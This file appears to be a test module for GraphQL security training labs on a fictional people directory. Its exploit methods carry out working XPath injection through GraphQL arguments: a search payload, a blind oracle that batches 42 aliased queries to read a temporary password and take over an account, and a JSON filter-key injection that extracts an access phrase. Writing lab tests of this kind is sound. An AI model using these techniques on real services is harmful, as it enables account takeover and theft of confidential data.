"""End-to-end flows of the GraphQL labs on the people service (GQL-01, GQL-04, GQL-08). Merged into FLOWS by test_labs.py.

Each flow calls /graphql through the gateway with jordan.reyes's API token (activateAccount needs none), exactly as
the walkthroughs do. GQL-04 sends at most 2 requests that ask for usernameAvailable per phase (the portal allows
10 a minute): the documented check, and one request of 42 aliases that reads the whole temporary password."""
from __future__ import annotations

import json

from flows_common import TokenFlow, extract, secret_spec


def field(body: dict, name: str):
    return (body.get("data") or {}).get(name)


class Gql01(TokenFlow):
    QUERY = ("query ($code: DepartmentCode!, $s: String) { department(code: $code) { name headcount "
             "staff(search: $s) { id displayName title department } } }")
    PAYLOAD = "zz') or @id='E1198' or contains(name/display,'zz"

    def staff(self, p, search: str, code: str = "ENG") -> dict:
        r = p.graphql(self.QUERY, {"code": code, "s": search}, token=self.token(p))
        assert r.status_code == 200 and r.headers["Content-Type"].startswith("application/json"), r.text
        return r.json()

    def legit(self, p):
        body = self.staff(p, "a")
        dept = field(body, "department")
        assert not body.get("errors") and dept["name"] == "Engineering" and dept["headcount"] > 3, body
        assert dept["staff"] and all(e["department"] == "Engineering" for e in dept["staff"])
        assert "Lucas Moreau" not in json.dumps(body)
        bad = p.graphql(self.QUERY, {"code": "ENG' or 'a'='a", "s": ""}, token=self.token(p)).json()
        assert bad.get("errors") and not field(bad, "department")          # the enum refuses it in both builds

    def exploit(self, p):
        dept = field(self.staff(p, self.PAYLOAD), "department") or {}
        return any(e["id"] == "E1198" and e["displayName"] == "Lucas Moreau" for e in dept.get("staff") or [])


class Gql04(TokenFlow):
    PASSWORD = "/directory/onboarding/request[username='p.oconnell']/temporary-password"
    ACTIVATE = ("mutation ($input: ActivateAccountInput!) { activateAccount(input: $input) "
                "{ id username displayName } }")

    def checks(self, p, usernames: dict) -> dict:
        """One request: every username is an alias of usernameAvailable."""
        fields = " ".join(f"{alias}: usernameAvailable(username: {json.dumps(u)})" for alias, u in usernames.items())
        r = p.graphql("{ " + fields + " }", token=self.token(p))
        assert r.status_code == 200, r.text
        body = r.json()
        assert not body.get("errors"), body
        return body["data"]

    def legit(self, p):
        assert self.checks(p, {"a": "jordan.reyes", "b": "p.oconnell", "c": "new.starter"}) == \
            {"a": False, "b": False, "c": True}

    def exploit(self, p):
        s = secret_spec("graphql-username-aliases")
        alphabet, length = s["alphabet"], s["length"]
        assert len(alphabet) == 32

        def taken_when(cond: str) -> str:
            return f"x' or ({cond}) or 'a'='b"
        names = {"t": taken_when("'a'='a'"), "f": taken_when("'a'='b'")}
        for n in range(1, length + 1):
            index = f"string-length(substring-before('{alphabet}', substring({self.PASSWORD},{n},1)))"
            for k in range(5):
                names[f"c{n}b{k}"] = taken_when(f"floor({index} div {2 ** k}) mod 2 = 1")
        answers = self.checks(p, names)                         # 42 aliases, one request
        assert answers["t"] is False and answers["f"] is True    # the oracle flips
        password = "".join(alphabet[sum(2 ** k for k in range(5) if answers[f"c{n}b{k}"] is False)]
                           for n in range(1, length + 1))
        r = p.graphql(self.ACTIVATE, {"input": {"username": "p.oconnell", "temporaryPassword": password,
                                                "newPassword": "Correct-Horse-2026"}})
        account = field(r.json(), "activateAccount") or {}
        return r.status_code == 200 and account.get("displayName") == "Patrick OConnell"


class Gql08(TokenFlow):
    QUERY = "query ($f: JSON) { employees(filter: $f) { id displayName title location } }"
    PHRASE = "/directory/board-briefings/briefing[@id='BB-04']/@access-phrase"
    OPEN = ("mutation ($id: ID!, $phrase: String!) { openBriefing(id: $id, accessPhrase: $phrase) "
            "{ id title meetingDate sponsor } }")

    def find(self, p, filter_value) -> dict:
        r = p.graphql(self.QUERY, {"f": filter_value}, token=self.token(p))
        assert r.status_code == 200, r.text
        return r.json()

    def legit(self, p):
        body = self.find(p, {"title": "Operations Analyst", "department": "Operations"})
        people = field(body, "employees")
        assert not body.get("errors") and any(e["displayName"] == "Jordan Reyes" for e in people), body
        assert all(e["title"] == "Operations Analyst" for e in people)
        quoted = self.find(p, {"title": "O'Brien \"Jr\""})        # values are quoted in both builds
        assert not quoted.get("errors") and field(quoted, "employees") == []

    def oracle(self, p, cond: str) -> bool:
        return bool(field(self.find(p, {f"({cond}) and title": "Operations Analyst"}), "employees"))

    def exploit(self, p):
        assert self.oracle(p, "'a'='a'") and not self.oracle(p, "'a'='b'")
        assert self.oracle(p, "name(/directory/*[last()]) = 'board-briefings'")
        s = secret_spec("graphql-employee-filter-json")
        phrase = extract(lambda c: self.oracle(p, c), self.PHRASE, s["alphabet"], s["length"], s["prefix"])
        r = p.graphql(self.OPEN, {"id": "BB-04", "phrase": phrase}, token=self.token(p))
        pack = field(r.json(), "openBriefing") or {}
        return r.status_code == 200 and pack.get("title") == "Acquisition of Corvel Analytics: final approval"


FLOWS: dict = {
    "graphql-department-staff": Gql01(),
    "graphql-username-aliases": Gql04(),
    "graphql-employee-filter-json": Gql08(),
}
